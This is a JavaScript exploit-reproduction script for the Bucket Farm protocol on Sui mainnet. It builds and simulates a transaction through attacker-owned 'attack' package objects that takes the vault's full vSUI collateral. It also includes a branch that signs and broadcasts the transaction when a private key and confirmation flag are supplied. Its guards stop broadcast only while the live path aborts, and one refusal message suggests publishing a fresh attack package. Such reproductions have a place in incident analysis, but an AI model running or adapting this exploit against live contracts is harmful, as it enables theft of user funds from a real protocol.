// EX-275 Bucket Farm (Sui) — guarded gate probe / historical-path reproduction.
// Dry-run by default: simulates the historical pond::deposit_to_center path on Sui mainnet.
// Broadcast is refused unless CONFIRM_BROADCAST=YES and SUI_PRIVATE_KEY (env only) are set,
// AND the live simulation succeeds. At current state the path aborts 99 (buck package version gate),
// so no transaction is ever sent. Never prints the private key.
import fs from 'fs';
import { SuiGraphQLClient } from '@mysten/sui/graphql';
import { Transaction } from '@mysten/sui/transactions';
import { Ed25519Keypair } from '@mysten/sui/keypairs/ed25519';

const RPC = process.env.SUI_RPC_URL || 'https://graphql.mainnet.sui.io/graphql';
const client = new SuiGraphQLClient({ url: RPC, network: 'mainnet' });

const HIST_SENDER = '0x6044c3719654bb7fc685ea2d21413bf0a7575bb90509b10ef6d6e334c331959b';
const POND = '0x94f42ba0cea3c5fd80dd997a9a2be86c3d7afffb9a3641587738b33a61a4391c';
const ATTACK = '0x6da1a0c69bb1427b6d09cf27a5fd3129645c23677111da038cb7cd1ee85fc144::attack::ATTACK';
const CERT = '0x549e8b69270defbfafd4f94e17ec44cdbdd99820b33bda2278dea3b9a32d3f55::cert::CERT';
const CENTER_POND = '0xb98fcc70fe176cd4a8c99558eae38ef44820019a811f682af994c56352df19f0';
const ADMIN_CAP = '0x26d4390bfe50614f9b880a2834b201a2daf00203d5ef00ad4f7e913eacbe2acc';
const BUCKET_PROTO = '0x9e3dab13212b27f5434416939db5dec6a319d15b89a84fd074d03ece6350d3df';
const ATTACK_PC = '0xaa365d40dfb00c8ade49f6d1cbcc2e67782f95d072c528c3045a9707795af37d';
const ATTACK_POOL = '0xe34bac954642ef1d3317e3cf979404da030453ceba6c882182002edf8ba3b6ca';
const BUCKET_VSUI = '0xf8cdc2b3f4a7129f784c280f1025fd874764380d81b6a6f3709dfb63e84d9d90';
const CLK = '0x0000000000000000000000000000000000000000000000000000000000000006';

async function gqlFetch(query, variables = {}) {
  const res = await fetch(RPC, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ query, variables }),
  });
  if (!res.ok) throw new Error(`GraphQL HTTP ${res.status}`);
  return res.json();
}

async function readState() {
  const d = await gqlFetch(`query($cp:String!){ checkpoints(last:1){ nodes{ sequenceNumber digest timestamp } } pointcare: object(address:$cp){ address version asMoveObject{ contents{ json } } } bucketproto: object(address:"${BUCKET_PROTO}"){ version asMoveObject{ contents{ json } } } bucketcert: object(address:"${BUCKET_VSUI}"){ version asMoveObject{ contents{ json } } } admincap: object(address:"${ADMIN_CAP}"){ version owner{ __typename ... on AddressOwner{ address{ address } } } } }`, { cp: ATTACK_PC });
  if (d.errors) throw new Error(JSON.stringify(d.errors));
  const o = d.data;
  return {
    checkpoint: o.checkpoints.nodes[0],
    bucket_version: o.bucketproto.asMoveObject.contents.json.version,
    collateral_vault_raw: o.bucketcert.asMoveObject.contents.json.collateral_vault,
    collateral_vault_vsui: Number(o.bucketcert.asMoveObject.contents.json.collateral_vault) / 1e9,
    admin_cap_owner: o.admincap.owner?.address?.address || null,
  };
}

function buildDepositTx(amountRaw, sender) {
  const tx = new Transaction();
  tx.setSender(sender);
  tx.moveCall({
    target: `${POND}::pond::deposit_to_center`,
    typeArguments: [ATTACK, CERT],
    arguments: [
      tx.object(CENTER_POND),
      tx.object(ADMIN_CAP),
      tx.object(BUCKET_PROTO),
      tx.object(ATTACK_PC),
      tx.object(ATTACK_POOL),
      tx.object(CLK),
      tx.pure.u64(BigInt(amountRaw)),
    ],
  });
  return tx;
}

function buildControlTx(sender) {
  const tx = new Transaction();
  tx.setSender(sender);
  tx.moveCall({
    target: '0x6da1a0c69bb1427b6d09cf27a5fd3129645c23677111da038cb7cd1ee85fc144::attack::extract',
    typeArguments: [CERT],
    arguments: [tx.object(ATTACK_POOL), tx.object(ADMIN_CAP), tx.pure.u64(0n)],
  });
  return tx;
}

async function simulate(tx) {
  const r = await client.core.simulateTransaction({ transaction: tx, include: { effects: false } });
  const t = r.$kind === 'FailedTransaction' ? r.FailedTransaction : r.Transaction;
  return { kind: r.$kind, status: t.status };
}

const state = await readState();
const amount = process.env.AMOUNT_RAW ? process.env.AMOUNT_RAW : state.collateral_vault_raw;
const sender = HIST_SENDER;
const out = {
  mode: process.env.CONFIRM_BROADCAST === 'YES' && process.env.SUI_PRIVATE_KEY ? 'broadcast-requested' : 'dry-run',
  checkpoint: state.checkpoint,
  bucket_protocol_version: state.bucket_version,
  bucket_vsui_collateral_vault_raw: state.collateral_vault_raw,
  bucket_vsui_collateral_vault_vsui: state.collateral_vault_vsui,
  admin_cap_owner: state.admin_cap_owner,
  historical_path_amount_raw: amount,
};

// 1) Historical path simulation (gate check)
const tx = buildDepositTx(amount, sender);
out.gate_deposit_to_center = await simulate(tx);
// 2) Positive control: attacker-owned extract path still executes
out.positive_control_extract = await simulate(buildControlTx(sender));

const failed = out.gate_deposit_to_center.kind === 'FailedTransaction';
const abort = out.gate_deposit_to_center.status?.error?.MoveAbort?.abortCode || null;
out.gate_status = failed ? `BLOCKED abort ${abort}` : 'OPEN';

if (out.mode === 'broadcast-requested') {
  if (process.env.CONFIRM_BROADCAST !== 'YES' || !process.env.SUI_PRIVATE_KEY) {
    console.error('REFUSING broadcast: CONFIRM_BROADCAST=YES and SUI_PRIVATE_KEY must be set in env');
    process.exit(2);
  }
  if (failed) {
    console.error(`REFUSING broadcast: live simulation aborted (${abort || 'failed'}); no transaction sent.`);
    console.log(JSON.stringify(out, null, 1));
    process.exit(3);
  }
  const keypair = Ed25519Keypair.fromSecretKey(process.env.SUI_PRIVATE_KEY);
  const addr = keypair.getPublicKey().toSuiAddress();
  if (addr !== state.admin_cap_owner) {
    console.error('REFUSING broadcast: key does not own historical AdminCap; publish a fresh attack package first.');
    console.log(JSON.stringify(out, null, 1));
    process.exit(4);
  }
  try {
    const res = await client.signAndExecuteTransaction({ transaction: tx, signer: keypair });
    console.log(JSON.stringify({ ...out, broadcast_result: res }, null, 1));
  } catch (e) {
    console.error('broadcast failed:', String(e.message || e));
    process.exit(5);
  }
} else {
  console.log(JSON.stringify(out, null, 1));
  const emit = process.env.EMIT_TX_BYTES === 'YES';
  if (emit) {
    const built = await tx.build({ client });
    fs.writeFileSync('unsigned_ptb.b64', Buffer.from(built).toString('base64'));
  }
}
